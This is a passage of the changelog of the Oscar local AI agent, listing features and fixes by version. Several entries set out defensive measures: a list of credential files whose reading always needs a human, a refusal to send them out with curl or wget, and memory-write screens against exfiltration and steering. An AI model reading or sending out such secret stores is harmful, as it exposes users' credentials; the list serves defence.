  `cmd:`) that cannot be read now says why, for the common cases, in Oscar's
  words with the way out (the vault is locked: `bw unlock`; not logged in or
  signed in; no such item; a refused access token), once instead of three
  times, and the error says the key is a reference that could not be read
  instead of claiming it is not set. The program's own output is still
  never shown: it can name the reference.

### Added
- KeePass: an API key can be `kp://<entry>/<field>` in `credentials.env`,
  read from a KeePass database with KeePassXC's own `keepassxc-cli`
  (nothing to install if you do not use it). `vault_keepass_db` names the
  database; it opens with a key file (`vault_keepass_key_file`), a password
  (`OSCAR_KEEPASS_PASSWORD`, given on the CLI's input, never its command
  line) or both. Fields: password, username, url, notes, title, totp or a
  custom attribute; the entry's path may have groups. A key file suits the
  gateway service. Tested end to end with KeePassXC 2.7.
- The manual shows Vaultwarden (a self-hosted Bitwarden server) with
  `bw://` references and the browser vault: point the Bitwarden CLI at it
  (`bw config server https://…`), log in and unlock. Tested end to end
  against Vaultwarden 2026.6 with the Bitwarden CLI 2026.11; the CLI needs
  HTTPS.

## [0.1.21] - 2026-11-26

### Fixed
- `model <id>` in the chat gateways said "this conversation only" but stayed
  after `new` and `reset`: every new conversation in that chat kept the old
  choice, and changing the default model seemed to do nothing. A new
  conversation now starts on the default model and says so; `status` says
  when the model is the chat's own choice and how to go back (`model
  reset`, `new`). In a room where each person has a conversation of their
  own, the choice is the room's and stays.
- Two `new` in the same second in a chat gateway no longer fail (the second
  conversation got the same id as the first).
- A command or file tool that names Oscar's own folder is refused as
  before, and the refusal now says how to read settings (`oscar config show`,
  `oscar config get <key>`).
- `oscar config list` is another name for `oscar config show` (models and
  people guessed it and got an error).
- The built-in `oscar-agent` skill tells Oscar to read and change settings
  through its own commands (`oscar config show|get|set`, `oscar model set`,
  `oscar logs`) instead of asking you, that settings changes need no
  restart of the gateway, and how a chat's `model` choice ends. An
  installed copy you have not edited is replaced on the next start.

## [0.1.20] - 2026-11-26

### Fixed
- Scheduled jobs take every reasoning level: `oscar cron add|edit
  --reasoning` and the `cronjob` tool refused `minimal` and `max`, which
  the rest of Oscar accepts. `--reasoning`, `oscar cron` and
  `OSCAR_REASONING_EFFORT` now list all seven levels in their help and
  errors; they named five.

## [0.1.19] - 2026-11-26

### Changed
- `oscar config set reasoning_effort <level>` says what the configured
  model does with it: ignored when Oscar knows no reasoning setting for it
  (GLM on OpenCode Go, for one), or sent as the nearest level it has
  (`max` as `xhigh`). Oscar used to report "max reasoning" set when the
  model ignored it.

## [0.1.18] - 2026-11-26

### Added
- The CLI reference shows a conversation driven from a script: start a
  session with `oscar run --json`, keep its id, send more with `--session`,
  and read the last reply from `oscar sessions export --format json`.

## [0.1.17] - 2026-11-26

### Fixed
- The built-in `oscar-agent` skill, how Oscar knows itself, said every new
  skill becomes a proposal. That has not been so since 0.1.1: your own
  skills change at once through `skill_manage` (approved like a file write,
  linted, scanned, kept in the skill history), and the background review
  proposes only after untrusted content or with `skill_review_apply =
  propose`. It also names `oscar mcp trust|untrust` now. An installed copy
  you have not edited is replaced on the next start after updating.

## [0.1.16] - 2026-11-26

### Fixed
- `oscar proposals accept a b c` (and `reject`) goes on past one that fails,
  says which, and exits 1 at the end; it used to stop at the first.
- A proposal that does not pass the skill lint says why when you accept it
  ("description is 69 chars; the index shows 60"), and `oscar proposals
  accept <id> --description "<text>"` accepts it with another description.
  A review that wrote a too-long description left a proposal nobody could
  accept.

## [0.1.15] - 2026-11-26

### Changed
- An approval in the chat gateways that offers no session grant says "I ask
  for this one every time" instead of "Dangerous: I ask every time": it
  was also shown for harmless tools of an untrusted MCP server (generating
  an image). The line above it still says why it asks (the danger, or the
  untrusted server).

## [0.1.14] - 2026-11-26

### Fixed
- Files queued with `send_file` during a long turn: one queued twice goes
  once, and ones the model removed before the end are left out with a
  single line naming them, instead of an error line each ("No such file or
  directory", two dozen of them after a turn that kept replacing its
  previews).

## [0.1.13] - 2026-11-25

### Fixed
- `vision_analyze` gives a reasoning vision model room to think before it
  answers (it used to run out of room and answer nothing), asks once more
  when the answer comes back empty, and then passes on what the model
  reasoned instead of failing. A model that cannot see uses it to check the
  images it made, and kept redoing them when it came back empty.

## [0.1.12] - 2026-11-25

### Added
- `oscar mcp trust <name>` and `oscar mcp untrust <name>`: vouch for a
  server `oscar import` brought in untrusted (its tools then ask by your
  approval mode, like any other tool) or mark one untrusted, without
  editing `mcp.json`. Running chats and the gateway take it after
  `/reload-mcp`.

### Changed
- A picture, voice message or file that arrives while a turn is at work in
  a chat gateway still waits for a turn of its own, but the running turn is
  told it arrived and comes next. A text and its picture come as two
  messages; the model used to go looking for a picture it did not have.
- `steer <text>` in the chat gateways joins the running turn even before
  its first tool call (after the first batch of tool results); a turn that
  ends without a tool call takes it as the next message, as before.
- A message steered while the turn's first tools run joins the turn after
  them; it used to wait for the next turn until a first batch had finished.
- The memory tool says when a write is done ("Saved. This update is
  complete: do not repeat it"), and replacing an entry with the text it
  already has is reported as changing nothing; after a write and in a
  `list` it shows how full each file is now (the prompt shows memory as it
  was when the session started, so a model that had consolidated still saw
  "99%" there). Models used to replace the same entry over and over until
  the repeat guard stopped them.
- When the repeat or stall guard stops a turn in a chat gateway, the reply
  says so ("I stopped: I made the same memory call 6 times in a row…", with
  `retry`) instead of "please resend the message", which only went round
  again; a standing goal pauses there.

## [0.1.11] - 2026-11-25

### Added
- Skill proposals can be accepted or rejected several at once: `accept all`,
  or a list of ids (`accept p-1 p-2`, commas work too), in the chat
  (`/accept`), the chat gateways (`!accept`) and `oscar proposals accept`.
  Before, each id had to be typed out on its own. Accepting stays yours:
  Oscar can't accept its own proposals.
- Tab completes proposals: after `/accept`, `/reject` or `/skills approve`
  it offers `all` and the proposals waiting, with the skill's name and what
  it is for; typing part of the name finds one, and Tab adds one more id
  each time.
- The skill-approval words work as well: `skills pending`, `skills diff
  <id>` (the whole change and why), `skills approve <id>` or `all`, `skills
  reject <id>` or `all`, and `skills approval on|off` (sets
  `skill_review_apply`; in the chat gateways changing it is for admins).

### Changed
- A picture or file sent without words no longer starts a guessed task:
  the model is told to ask what you want done with it when that isn't
  clear. The vision model that describes pictures for models that can't see
  names an app or site only when its name is visible.
- A chat whose terminal goes away (an SSH connection that drops) is no
  longer lost track of: the next chat started in that folder says the last
  one was cut off and gives its `/resume <id>` (`oscar -c` also starts
  there). The chat still ends as the hang-up would have; inside `tmux` or
  `screen` it keeps running instead.
- Ctrl+V over SSH says what works (copy the picture to the server and use
  `/image`, or paste a path there) instead of advising a clipboard tool the
  server can't use: a terminal passes no images.

### Fixed
- A recalled Mnemosyne memory that starts with a multi-byte character
  (`Oscar’s note…`) no longer aborts Oscar: the chat closed and the gateway
  restarted over and over. The same slip (cutting text at a byte inside a
  character) is fixed where scheduled jobs' answers are checked for their
  silent and failure markers, in model names, in the approval checks of
  short options like `-é…`, and in card expiry dates. Thanks to
  RockyRoad226 for finding and reporting it.
- The full-screen chat's startup notes were wiped before they showed: the
  model switched by `model_auto`, the note when a chat hands a session back,
  and "Skills loaded" with `-s`. They show now.
- A proposal id is a plain name: `accept`, `reject` and `show` refuse
  anything that would reach outside the proposals folder.

## [0.1.10] - 2026-11-25

### Added
- Select with the mouse, and it is on the clipboard: in the full-screen
  chat, drag over the transcript and the text is highlighted as you go and
  copied when you let go (`copied 123 characters` in the input box's
  title); a double click copies a word, a triple click a row. Over SSH it
  goes through the terminal (OSC 52), on a desktop through `wl-copy`,
  `xclip`, `xsel` or `pbcopy`, as `/copy` does; a selection longer than
  terminals take is cut at 74 KB, and the title says so. Wrapped paragraphs
  come back as one line, without the label indent, tool card borders, code
  block padding or trailing blanks. A key, Esc, a click, or new output
  clears the highlight; the wheel still scrolls and Shift+drag is still the
  terminal's own selection. `copy_on_select = "off"` (or
  `OSCAR_COPY_ON_SELECT=off`) keeps the old behaviour. See
  [chat-and-tui](docs/chat-and-tui.md#selecting-and-copying).

## [0.1.9] - 2026-11-25

### Added
- `oscar import` names what still lives in your previous agent's folders:
  an MCP server whose program (or a file it is given) is inside its home or
  its install, and a skill that refers to a file in its home. Each keeps
  working until that agent is removed, so the plan says to move the files
  and change the paths first.

## [0.1.8] - 2026-11-25

### Fixed
- `oscar gateway restart` (or `stop`) run by Oscar itself, from its own
  shell during a turn, no longer hangs that turn for the drain timeout and
  cuts it off: it asks systemd without waiting, the turn ends, and the
  gateway restarts right after. It also says that model and setting changes
  in config.toml need no restart.
- A gateway service is only taken as this Oscar home's when its unit's
  `OSCAR_HOME` names this home: a second home on the same machine (or a
  test) no longer reports another home's service as its own.
- `oscar doctor`'s verdict is a problem (exit 1) when `sandbox = workspace`
  is chosen but the workspace sandbox cannot start here, since `bash` then
  refuses every command; it used to say "ok", so health checks missed it.

## [0.1.7] - 2026-11-24

### Changed
- The full-screen chat's `/model` completions (as you type `/model `) say
  which provider or subscription each model runs on, with its lab and
  context window (`OpenCode Go · Z.ai · 1000k window`), and also list the
  models of every other provider you have a key or sign-in for, written
  `provider:model`, as the picker does.

## [0.1.6] - 2026-11-24

### Changed
- A bare `/model` also lists the models of every other provider you have a
  key for or are signed in to (an `openai-codex` chat shows `opencode-go:`
  models when OpenCode Go has a key), grouped by provider; picking one
  switches provider and model for the chat, and `--global` still saves it.
  Those lists come from the cache or the built-in list, never a request, so
  a slow provider does not hold the list up. The line chat lists up to 60.
  Contributed by RockyRoad226 (merge request !2).

## [0.1.5] - 2026-11-24

### Fixed
- Matrix: a group room whose member count a sync did not carry (after a
  restart, when nothing about its members changed) is no longer taken for
  a private chat. Oscar asks the homeserver for its members once, so a
  message there still needs a mention and a stranger's message is
  ignored, as in any group room, instead of being answered "Not allowed".
- A "Not allowed" answer that cannot be sent (a room Oscar may not post
  in, the platform down) no longer leaves the stranger's message running
  for ever (which also held up a restart waiting for idle): it is logged
  and the message ignored.

## [0.1.4] - 2026-11-24

### Added
- Ten more colour themes, all built in and chosen the same way as the
  others (`theme` in config.toml, `OSCAR_THEME`, `/theme <name>`, Tab
  completes): `nord`, `dracula`, `one-dark`, `monokai`, `rose-pine`,
  `kanagawa`, `everforest`, `solarized-dark`, `ayu-dark` and `nightfox`,
  each in its own palette down to the background. `solarized` and
  `solarised` are aliases of `solarized-dark`, `onedark` of `one-dark`,
  `rosepine` of `rose-pine`, `ayu` of `ayu-dark`. Every theme's colours
  read at WCAG's 4.5:1 on its background and 3.5:1 in code blocks and
  approval boxes: where a theme's own greys, reds or headings fall short,
  they are lifted a shade in the same hue, and Dracula's and Monokai's
  raised boxes are a little darker. See
  [chat-and-tui](docs/chat-and-tui.md#themes).
  **If you made a skin with one of these names** (for example
  `skins/nord.toml` or `skins/solarized.toml`), it is no longer loaded —
  a built-in name wins and `/reload` logs why; rename the file (say
  `skins/my-nord.toml`) and `/theme my-nord` to keep your colours.
  Contributed by RockyRoad226 (merge request !1); oscar-agent.com has the
  same fourteen themes.

### Changed
- Gruvbox's error red is a shade lighter (`#fb533f`, was `#fb4934`), to
  read at 4.5:1 like every other theme's colours. A skin with
  `base = "gruvbox"` that sets its own `bad` is unchanged.

### Fixed
- `install.sh` names the command that installs a signature checker on
  the system it runs on (`dnf install minisign`, `apk add minisign`,
  `pacman -S minisign` …) when neither minisign nor OpenSSL 3 is there,
  instead of always suggesting `apt`.

## [0.1.3] - 2026-11-24

### Fixed
- In the line chat, `/compress`, `/refine` and `/learn` report `working`
  to Herdr while they run (then `idle`), as turns do.

## [0.1.2] - 2026-11-24

### Added
- Oscar shows up as an agent in Herdr and other status-aware terminals: the
  full-screen chat, the line chat and `oscar run` on a terminal report what
  Oscar is doing with OSC 7501, the Program Status Protocol: `idle`,
  `working` during a turn, `blocked` while an approval (`permission`), a
  question (`question`) or a sign-in or secret prompt (`auth`) waits for
  you, `done` after a turn (until the next one), `error` after a failed
  one, and cleared on leaving (also Ctrl+C, SIGTERM and a crash), so the
  terminal never keeps a stale status. `terminal_status` (or
  `OSCAR_TERMINAL_STATUS`): `auto`, the default, reports in a Herdr
  terminal (`HC_TERMINAL_ID` set), `on` in any terminal, `off` never;
  nothing is ever written into a pipe or a file. See
  [chat-and-tui](docs/chat-and-tui.md#terminal-status-herdr-and-others).
- Oscar's icon for the Herdr app (`contrib/herdr/oscar.svg`, also at
  https://oscar-agent.com/brand/herdr/oscar.svg), and how to add Oscar to
  Herdr's `programs.json` so it shows there with its name and icon, and in
  the new-agent menu: see
  [chat-and-tui](docs/chat-and-tui.md#oscars-icon-in-herdr).

## [0.1.1] - 2026-11-24

### Added
- The model pickers (`/model` in the full-screen chat, `!model` in chats,
  `oscar model`, editors over ACP) show the lab behind each model and its
  context window (`Z.ai · 1000k window`, `Moonshot AI`) instead of the API
  type; `oscar model list` adds the lab before it.
- `web_fetch` can read pages through Firecrawl, self-hosted
  (`FIRECRAWL_API_URL`) or hosted (`FIRECRAWL_API_KEY`): their main content
  as markdown. `web_fetch_backend` (`auto`, the default, uses Firecrawl when
  one of those is set; `builtin`; `firecrawl`) chooses, and `oscar doctor`
  shows it on the `web_fetch` line. The URL is checked like a direct fetch
  before Firecrawl gets it, and where Firecrawl says it read the page is
  checked afterwards (private, cloud metadata, blocked or unreported: no
  text). When Firecrawl fails, the built-in fetcher tries once and the
  result says so.
- `oscar doctor` has a `learning` line: when the skill and memory reviews
  run and whether skill changes are written at once or proposed.
- `oscar import` brings over the models your previous agent used for side
  tasks. The `provider:model` most of them shared becomes `aux_model`;
  image descriptions, summaries, titles, the approval judge and background
  reviews (its curator) get `vision_model`, `compression_model`,
  `title_model`, `approval_model` and `review_model` where theirs differed.
  As with the other settings, only keys config.toml does not have yet are
  written (its comments kept), each shown in the dry run and checked like
  `oscar config set`. Providers Oscar does not have, side tasks it has no
  setting for, and per-task reasoning and timeouts are listed as left out.
- A local MCP server's `args` and `env` values may use `${NAME}` (from the
  environment or credentials.env), like a remote server's headers, so its
  key stays out of mcp.json; an untrusted server reads only
  `MCP_<SERVER>_*`. `oscar import` now turns a server's secret environment
  value into such a reference (the value goes to credentials.env with
  `--keys`) instead of leaving it out.
  See [getting started](docs/getting-started.md#coming-from-another-agent).

### Changed
- `oscar gateway serve` without a chat platform says so and keeps running
  for the scheduled jobs (and the board worker, webhooks and the curator),
  instead of stopping; `oscar gateway install --start` starts it with a
  note. Jobs made in a terminal now run without setting up a chat platform.
- SSH client configuration in `~/.ssh` other than `config` (a `*.conf` or
  `*.config` file, `config.d/`) is read without asking, in the shell and the
  file tools: it names hosts and key paths, not keys. Private keys still
  always ask.
- A running chat gateway follows config.toml's model: after `oscar model
  set`, `!model … --global` or an edit, the next message runs on the new main
  model without a restart (scheduled jobs, the board worker, webhooks and the
  boot prompt too). Before, the gateway kept the model it started with.
- `!model reset` makes a room follow the configured model again. It used to
  pin the room to the model the gateway started with while saying it was
  back on the configured one.
- A shell command that reads a secret store always asks a human, in every
  approval mode (auto and smart included), whatever the rules; with nobody
  to ask it is refused. Secret stores: other agents' key files (`.env`,
  `auth.json` and credential files in their home folders,
  `~/.claude/.credentials.json`, `~/.claude.json`, `~/.codex/auth.json`,
  `~/.config/gh/hosts.yml`), SSH private keys, `~/.aws/credentials`,
  `~/.netrc`, `~/.docker/config.json`, `~/.kube/config`,
  `~/.git-credentials`, `~/.pgpass`, `~/.npmrc`, `~/.pypirc`, GnuPG private
  keys, and `.env` files outside the workspace; reading Oscar's own
  `credentials.env`, `matrix.env` or `*-secret` files, in any of its homes,
  is refused outright. Reading covers `cat`, `grep`, `head`, `cut`,
  `base64`, `cp`, `tar`, `source`, `< file`, paths in `python -c` code and
  more, however the path is written (`~`, `$HOME`, a variable, `cd`, a glob
  such as `~/.ssh/*`) and wherever it sits (`$( … )`, `sh -c`, `env`,
  `sudo`). The prompt names the file and what it
  holds, never its contents. Listing names (`ls`, `stat`, `find`) and using
  a key (`ssh -i`) are judged as before, and so is a `.env` file in the
  workspace. Sending one by `curl`/`wget` is refused, and the file tools do
  not read them. The model is told never to print secrets or any part of
  them, and to prefer the `task` tool and `vision_analyze` over starting
  another oscar from the shell. See [secret
  stores](docs/approvals-and-sandbox.md#secret-stores-reading-keys-always-asks).
- Chat gateways: the activity message shows what each call does. In
  `progress = all` and `new` a command appears in a code block (its first
  line, cut at `tool_preview_length` characters, default 40) and any other
  call with its main argument (`📖 read_file: "src/main.rs" ✓ 0.1s`);
  `verbose` shows the whole command and every argument. Previews are
  redacted. When the model's text (or any other message) is posted while a
  turn runs, the next calls go into a new activity message under it, so
  "Let me check the config:" is followed by the commands it introduces;
  `cleanup_progress` removes all of the turn's activity messages. See
  [tool activity](docs/chat-gateways.md#tool-activity).
- **Skills are learned at once by default.** The background skill review
  and `/learn` now create or patch the skill right away through
  `skill_manage` (`skill_review_apply = "direct"` is the default): the same
  lint and skill scan, locked skills never touched, every change in the
  skill ledger (`oscar skills history`, `oscar skills rollback <name>`
  undoes it), and a short notice in the conversation saying what was
  created or updated (as `review_notice` says). To keep deciding every
  change yourself, set `skill_review_apply = "propose"`: proposals and
  `/accept` / `!accept` work as before. Since `!learn` now writes skills,
  it is for the bot's admins unless writes are set to `propose`. Reviews,
  `/learn` and accepted proposals may improve any unlocked skill in your
  folder (one you wrote, adopted or imported, or the agent's own); lock a
  skill (`oscar skills lock <name>`) to keep them off it.
- **One trigger for the skill review: `creation_nudge_interval`** (default
  10; 0 turns it off). The review runs at the end of a turn once that many
  tool-calling steps passed since the last skill review or the last
  `skill_manage` call, counting only where the skills tools are offered;
  nothing is added to the conversation. `review_skill_after` is its older
  name and still works; when both are set, `creation_nudge_interval` wins
  (with one warning). `oscar run` on a terminal follows the same count
  instead of reviewing after every run, and a run from a script, like
  scheduled jobs and the HTTP API, is no longer reviewed.
- The skill review aims for an update whenever a session had reusable work
  (a technique that worked, a correction or preference you stated, a skill
  that proved wrong): it first extends the skill that was in play (it is
  shown the skill's current text), then adds a support file
  (`references/<topic>.md`) under it, and only then makes a new skill named
  for the class of task.
- **What the background reviews learn from untrusted content waits for
  you.** When a conversation read web pages, search results, browser
  pages, an untrusted MCP server (its read-only tools too), mail, a
  remote image or other people's messages (a group conversation with
  several senders, Telegram's observe mode, earlier channel messages)
  since its last review, the skill review's change becomes a proposal and
  the memory review's changes go to `memory pending`, each with a notice
  saying why ("this conversation read web/untrusted content (web_fetch),
  so the skill change waits for your !accept"). Conversations with only
  your own messages, local files and Oscar's own tools are written at once
  as before. `review_untrusted = "direct"` (`OSCAR_REVIEW_UNTRUSTED`) writes
  after untrusted content too; `/refine` follows the same rule. `/learn`
  from a web address you name is still written at once, and its ledger
  entry says where the content came from. See [persistence and
  poisoning](docs/approvals-and-sandbox.md#persistence-and-poisoning).
- **A memory provider's write tools are screened like the built-in
  memory.** `hindsight_retain`, `mem0_add`, `mem0_update`,
  `honcho_profile`, `honcho_conclude`, `supermemory_store`,
  `retaindb_remember`, `brv_curate`, `cognee_remember`, `viking_remember`,
  `local_memory_add` and Mnemosyne's write tools refuse, before anything is
  sent, what the `memory` tool refuses (a credential, invisible or
  direction-changing characters, steering, deception, exfiltration, remote
  code, obfuscation; not its 2,000-character limit), with the same message; a
  credential is refused rather than stored redacted. Everything sent to a
  provider also loses invisible and direction-changing characters, and so
  do recalled memories before they are added to your message. The `local`
  provider drops extracted facts that fail the screen. What a provider
  extracts on its own side from the exchanges it is sent is not scanned by
  Oscar (see [memory providers](docs/connectors.md#memory-providers)).

### Fixed
- When the workspace sandbox cannot start, `oscar doctor` and the refusal
  `bash` gives say why and what fixes it, instead of blaming disabled user
  namespaces or a missing capsh: AppArmor's
  `kernel.apparmor_restrict_unprivileged_userns` on Ubuntu 23.10 and later
  (24.04 included) for users other than root, Debian's
  `kernel.unprivileged_userns_clone`, `user.max_user_namespaces = 0`,
  missing programs or a container, with what the probe itself reported.
  In host mode the `confinement` line no longer says execution is disabled
  (host commands do not need the sandbox). `oscar setup` says so when
  `workspace` is chosen on such a machine, and asks before keeping it. See
  [what the workspace sandbox needs](docs/approvals-and-sandbox.md#what-the-workspace-sandbox-needs).
- `oscar setup`'s workspace question describes the sandbox mode just
  chosen (in host mode the shell is not limited to `/work`), and a keyless
  local server's check says "the endpoint answers" rather than "the
  credential works".
- Oscar's home is made private (0700) by the run that creates it, as
  `oscar doctor --fix` would leave it; an existing home is not changed.
- `install.sh` names the next step on a new machine (`oscar setup`) instead
  of "oscar doctor: ok" (doctor passes when nothing is set up yet), says
  how to put the install folder on `PATH`, and checks that it can write
  the install folder before it downloads or builds anything (`--system`
  without root used to fail only after the download, with a bare `cp`
  error).

## [0.1.0] - 2026-11-24

The first release. Oscar is a local AI agent: one static binary for
Linux (x86_64 and aarch64) with no Python, Node or package manager needed,
extensible in Lua, with a terminal chat, one-shot runs, chat gateways and an
API, tools that run behind an approval gate in the sandbox you choose,
durable sessions, long-term memory, and skills that grow from your work.
Start with [getting started](docs/getting-started.md); every page is listed
in [docs/README.md](docs/README.md).

### Chat and TUI
- A full-screen chat (`oscar`) and a plain line chat (`--line`): a
  transcript with tool cards, a `/` command palette with Tab completion,
  input history shared by both chats with Ctrl+R search (lines that look
  like secrets are never saved), readline or vim editing keys, `$EDITOR`
  for long messages, clipboard images, `!command` shell mode, themes and
  skins, a status line and a footer under each turn.
- Typing while Oscar works redirects, queues or steers the turn
  (`busy_input_mode`); `/queue`, `/steer`, `/btw` and `/bg` for side
  questions and background prompts; `/agents` and a dock for helpers and
  background processes.
- Sessions in SQLite that survive a crash: titles, `/sessions` and
  `/resume`, `oscar -c` and `-r`, `/branch`, `/rewind`, `/undo`, `/retry`,
  `/save` (Markdown, JSON, HTML), `/insights` and `/usage` with costs,
  compression of long conversations, and `oscar sessions` to list, search,
  export, import (Claude Code, Codex), archive, pin, prune and repair.
- Standing goals (`/goal`), repeated prompts (`/loop`, with `--until` and
  self-pacing) and idle check-ins (`/heartbeat`) that persist across
  restarts; `/plan` for a read-only plan first; `/review` for an
  independent reviewer; `/diff`, `/context`, `/init` and `/rollback`.
- Voice mode in the full-screen chat: push-to-talk or hands-free, spoken
  replies, a free default voice and local speech-to-text with whisper.cpp.
- `/handoff` moves a conversation between the terminal and a chat, and
  back; `/worktree` and `-w` work in a git worktree of their own.

### Gateways
- Matrix (with end-to-end encryption), Telegram and Discord through one
  chat handler: `oscar gateway serve` runs every platform with a token,
  answers chats side by side, restarts a failing platform on its own and
  drains running turns on stop; `oscar gateway install` makes it a systemd
  service, and one bot token is only ever used by one gateway.
- The chat commands of the terminal in every chat (`!new`, `!model`,
  `!sessions`, `!queue`, `!approve`, `!goal`, `!kanban` …, `/` on Telegram
  with its menu and Discord slash commands), approvals with buttons or
  reactions, replies streamed and edited as they are written, and a
  `!help` per topic.
- Pictures, voice notes, videos, stickers, locations and files both ways;
  voice replies; long replies as files; files named in a reply sent along.
- Rooms shared by several people: a conversation per person or per room,
  admins, approvers, pairing codes for strangers, settings per room,
  Telegram forum topics, Discord threads and forums, Matrix threads, wake
  words, and proxies (HTTP, SOCKS5) per platform.
- Webhook triggers that start unattended turns, a boot prompt, `oscar send`
  and the `send_message` tool (asking first per chat), and an emergency
  stop (`!pause all`, `oscar pause`).
- An OpenAI-compatible API server (`oscar api serve`) with runs, server-sent
  events and approvals over the API, editors over ACP (Zed), Oscar as an
  MCP server, and the JSON-lines harness protocol (`oscar serve --jsonl`).

### Providers and models
- Many providers by name (OpenCode Go, OpenRouter, Anthropic, OpenAI and
  any OpenAI-compatible server, openai-codex sign-in, DeepSeek, Azure,
  Bedrock, Vertex, local servers and more), with per-model routing to the
  right API, a live model list and prices and limits from models.dev.
- `/model` everywhere (`provider:model`, aliases, `--global`, `--once`,
  `--reasoning`), named custom providers, per-model settings, side tasks on
  a cheaper model (`aux_model`, `title_model`), mixture of agents
  (`moa:<preset>`), fast mode and reasoning effort.
- Staying up when a provider fails: retries, fallback providers, automatic
  recovery, key pools with a choice of strategy, request and stream
  timeouts, and prompt caching (with an opt-in keep-warm for Anthropic).
- Keys only in `credentials.env` (mode 0600) or the environment, or read
  from 1Password, Bitwarden or a command when Oscar starts; never printed
  or logged. HTTPS trusts the bundled roots, the system store,
  `SSL_CERT_FILE`/`SSL_CERT_DIR` and your own `ca_bundle`, and certificate
  checks are never turned off.

### Tools and safety
- Files (read, write, edit, patch, search, documents such as PDF and
  Office files), a shell with background processes and pseudo-terminals,
  web search (a keyless tier by default) and fetch, a real Chromium
  browser with a vault for logins, cards and addresses the model never
  sees, vision, video, speech, image generation, `x_search`, MCP servers,
  your own Lua tools, helpers (`task`) and toolsets per surface.
- Every call goes through the approval gate: modes `auto` (the default;
  dangerous commands still ask a human), `ask`, `smart` (a reviewer model
  judges first) and `never`; allow and deny rules; unattended runs never
  wait for a person and refuse what needs one; every bypass is audited.
- Where commands run: the host, a workspace sandbox (user namespace and
  chroot, no network, `.git` mounted read-only), a Docker container or
  another machine over SSH; the workspace guard, protected and credential
  paths, a website blocklist, automatic checkpoints before file changes,
  and redaction of secrets in logs and outputs.
- A `--safe-mode` for troubleshooting (no plugins, hooks, MCP servers, Lua
  tools or project skills; approvals and the sandbox unchanged) and a sudo
  password asked hidden in the terminal chats only.

### Skills and learning
- Skills in the `SKILL.md` format: bundled ones inside the binary
  (read-only; `oscar-agent` explains Oscar itself from these docs), your
  own, and ones Oscar writes; installed from GitHub and skill hubs with a
  safety scan; bundles, per-room skills and skill settings.
- Long-term memory (`MEMORY.md`, `USER.md`) with optional approval of every
  change, a local memory provider on this machine and external ones.
- A learning loop: background reviews propose memories and skills from
  your work, `/learn` turns a source into a skill proposal, proposals wait
  for your decision (or apply directly when you choose), and the curator
  marks unused agent-written skills stale and archives them, never
  deleting without being asked.
- `SOUL.md` for Oscar's identity, personalities, and project context files
  (`AGENTS.md`, `OSCAR.md`, `CLAUDE.md`, `.cursorrules`); `oscar import`
  brings instructions, MCP servers and skills over from Claude Code, Codex
  and Cursor (never credentials).

### Automation
- Scheduled jobs (`oscar cron`, `!cron`, the `cronjob` tool): cron
  expressions, intervals and one-time runs in your time zone, per-job
  skills, model and folder, script and check jobs, delivery to any chat,
  re-runs after an unreachable provider, and ready-made blueprints.
- A kanban board shared with Oscar (`oscar kanban`, `!kanban`, the `kanban`
  tool) with comments, links, watches and an optional board worker.
- `oscar run` for scripts (stdin, JSON and stream-JSON output, exit codes,
  a usage file) and `oscar batch` for many prompts unattended.
- Hooks: your commands on session, turn, model-request, tool, approval,
  message, gateway and job events, which can block calls and rewrite tool
  results (a hook runs only once you allow it, and again after it
  changes), and signed event webhooks.
- Plugins with declared permissions (Lua tools, skills, hooks, MCP servers,
  commands and dashboard pages), from git, folders, archives and catalogs.

### Operations
- Signed releases: `install.sh` and `oscar update` verify the minisign
  signature of the release manifest and the SHA-256 and size of the archive
  before installing, keep the previous binary (`oscar update --rollback`),
  never update by themselves, and offer a stable and a beta channel.
- `oscar doctor` (with `--fix` and `--probe`), `oscar status`, `oscar logs`
  with secrets masked, `oscar config` (checked edits; every write to
  config.toml, from `oscar config` to `/model --global`, keeps your
  comments and order),
  backups and restores of one home or every profile, profiles side by side
  (also installed from a repository), shell completion and `oscar
  uninstall`.
- A local web dashboard (`oscar dashboard`) with token or password sign-in:
  status, chat with approvals, sessions, jobs, the board, skills, memory,
  MCP, channels, hooks, plugins, settings and logs.
- A Docker image and compose file for running Oscar in a container.

[Unreleased]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.92...main
[0.1.92]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.91...v0.1.92
[0.1.91]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.90...v0.1.91
[0.1.90]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.89...v0.1.90
[0.1.89]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.88...v0.1.89
[0.1.88]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.87...v0.1.88
[0.1.87]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.86...v0.1.87
[0.1.86]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.85...v0.1.86
[0.1.85]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.84...v0.1.85
[0.1.84]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.83...v0.1.84
[0.1.83]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.82...v0.1.83
[0.1.82]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.81...v0.1.82
[0.1.81]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.80...v0.1.81
[0.1.80]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.79...v0.1.80
[0.1.79]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.78...v0.1.79
[0.1.78]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.77...v0.1.78
[0.1.77]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.76...v0.1.77
[0.1.76]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.75...v0.1.76
[0.1.75]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.74...v0.1.75
[0.1.74]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.73...v0.1.74
[0.1.73]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.72...v0.1.73
[0.1.72]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.71...v0.1.72
[0.1.71]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.70...v0.1.71
[0.1.70]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.69...v0.1.70
[0.1.69]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.68...v0.1.69
[0.1.68]: https://gitlab.com/ArkHost/oscar-agent/-/compare/v0.1.67...v0.1.68
